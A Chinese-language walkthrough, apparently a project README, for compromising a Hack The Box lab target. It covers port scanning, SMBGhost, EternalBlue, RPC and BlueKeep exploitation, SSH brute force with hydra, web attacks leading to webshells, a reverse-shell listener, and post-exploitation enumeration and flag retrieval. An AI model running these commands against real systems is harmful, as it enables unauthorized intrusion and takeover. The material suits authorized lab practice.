# 🎯 HTB攻击完整流程

## 当前状态

✅ **Exploit框架已开发完成**
- Shellcode生成器 (纯Python)
- Shell监听器 (异步)
- Windows exploit (SMBGhost, EternalBlue, RPC Runtime)

✅ **HTB连接正常**
- 目标: 10.129.98.72
- VPN: 已连接 (10.10.15.42)
- Ping: 成功 (TTL=63)

❌ **常见端口都关闭**
- 需要完整端口扫描

---

## 第一步：端口扫描

### 方法1：使用Python脚本（推荐）

```bash
python backend/htb_quick_port_scan.py
```

或者双击：
```
backend/扫描HTB端口.bat
```

**特点**：
- ✅ 异步高速扫描
- ✅ 自动识别服务
- ✅ 给出攻击建议

### 方法2：使用nmap（如果已安装）

```bash
# 快速扫描
nmap -F 10.129.98.72

# 完整扫描
nmap -p- 10.129.98.72

# 详细扫描（带版本检测）
nmap -sV -sC -p- 10.129.98.72
```

---

## 第二步：根据开放端口选择攻击方式

### 场景A：发现SMB端口 (445)

**可用exploit**：
- CVE-2020-0796 (SMBGhost)
- CVE-2017-0143 (EternalBlue)

**执行**：
```bash
python backend/htb_exploit_tool.py
```

**配置**：
- 目标IP: 10.129.98.72
- 本机IP: 10.10.15.42
- 监听端口: 4444
- 选择exploit: 1 或 2

**成功标志**：
```
[+] ✅ 获得Shell!
[+] Session ID: 1
[+] whoami: nt authority\system
```

---

### 场景B：发现RPC端口 (135)

**可用exploit**：
- CVE-2022-26809 (RPC Runtime)

**执行**：
```bash
python backend/htb_exploit_tool.py
```

**配置**：
- 目标IP: 10.129.98.72
- 本机IP: 10.10.15.42
- 监听端口: 4444
- 选择exploit: 3

---

### 场景C：发现Web端口 (80/443/8080)

**攻击方式**：
1. Web漏洞扫描
2. SQL注入
3. 文件上传
4. 命令注入

**执行**：
```bash
# 完整扫描
python backend/scanner.py

# 或使用主机扫描器
python backend/host_scan_api.py --target http://10.129.98.72
```

**常见Web漏洞**：
- SQL注入 → 数据库访问 → Webshell
- 文件上传 → Webshell → 反向Shell
- 命令注入 → 直接RCE
- LFI/RFI → 读取敏感文件

---

### 场景D：发现SSH端口 (22)

**攻击方式**：
1. 暴力破解
2. 已知漏洞
3. 密钥泄露

**工具**：
```bash
# Hydra暴力破解
hydra -l root -P passwords.txt ssh://10.129.98.72

# 或使用常见密码
ssh root@10.129.98.72
# 尝试: admin/admin, root/root, root/toor
```

---

### 场景E：发现RDP端口 (3389)

**攻击方式**：
1. BlueKeep (CVE-2019-0708)
2. 暴力破解

**工具**：
```bash
# 使用Metasploit
msfconsole
use exploit/windows/rdp/cve_2019_0708_bluekeep_rce
set RHOSTS 10.129.98.72
exploit
```

---

## 第三步：获得Shell后的操作

### 1. 验证权限

```bash
whoami
whoami /priv
```

### 2. 信息收集

```bash
# 系统信息
systeminfo
hostname

# 用户信息
net user
net localgroup administrators

# 网络信息
ipconfig /all
netstat -ano
```

### 3. 查找Flag

```bash
# 用户flag
dir C:\Users\*\Desktop\user.txt /s
type C:\Users\[username]\Desktop\user.txt

# 管理员flag
dir C:\Users\Administrator\Desktop\root.txt /s
type C:\Users\Administrator\Desktop\root.txt
```

### 4. 权限提升（如果需要）

```bash
# 检查可利用的漏洞
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"

# 查找未打补丁的漏洞
wmic qfe list

# 常见提权方法
- 内核漏洞
- 服务配置错误
- 计划任务
- 注册表权限
```

---

## 故障排除

### 问题1：端口扫描没有发现开放端口

**原因**：
- 防火墙阻止
- 扫描速度太快被检测
- 端口范围不对

**解决**：
```bash
# 尝试慢速扫描
nmap -T2 10.129.98.72

# 尝试完整端口范围
python backend/htb_quick_port_scan.py
# 选择: 2 (完整扫描)
```

---

### 问题2：Exploit发送成功但没有Shell

**原因**：
- 目标已打补丁
- Shellcode不兼容
- 防火墙阻止反向连接

**解决**：
```bash
# 1. 检查监听器
nc -lvnp 4444

# 2. 尝试不同端口
# LPORT: 443, 80, 53 (常见允许端口)

# 3. 尝试正向Shell
# 连接到目标的端口而不是反向连接
```

---

### 问题3：目标崩溃或蓝屏

**原因**：
- Exploit不稳定
- 内存布局不匹配
- 系统版本不兼容

**解决**：
```bash
# 1. 等待目标重启
ping 10.129.98.72

# 2. 尝试其他exploit
# 不要用EternalBlue，容易导致蓝屏

# 3. 使用更稳定的方法
# Web漏洞 > SMB漏洞
```

---

## 成功案例

### 案例1：通过SMBGhost拿Shell

```
1. 端口扫描发现445开放
2. 运行: python backend/htb_exploit_tool.py
3. 选择: CVE-2020-0796
4. 等待30秒
5. 获得SYSTEM权限Shell
6. 读取flag: type C:\Users\Administrator\Desktop\root.txt
```

### 案例2：通过Web漏洞拿Shell

```
1. 端口扫描发现80开放
2. 运行: python backend/scanner.py
3. 发现SQL注入漏洞
4. 利用SQL注入上传Webshell
5. 通过Webshell执行命令
6. 反向Shell连接
7. 读取flag
```

---

## 重要提示

⚠️ **仅用于授权测试**
- HTB平台
- 自己的系统
- 获得书面授权的目标

⚠️ **不要用于**
- 未授权的系统
- 生产环境
- 非法活动

⚠️ **法律责任**
- 使用者自行承担
- 遵守当地法律
- 获得明确授权

---

## 快速命令参考

```bash
# 1. 端口扫描
python backend/htb_quick_port_scan.py

# 2. Windows Exploit
python backend/htb_exploit_tool.py

# 3. Web扫描
python backend/scanner.py

# 4. 监听Shell
nc -lvnp 4444

# 5. 连接测试
python backend/test_htb_connection.py
```

---

## 下一步

现在执行：

```bash
python backend/htb_quick_port_scan.py
```

找到开放端口后，根据上面的场景选择对应的攻击方式！

**祝你成功拿下HTB靶机！** 🎉
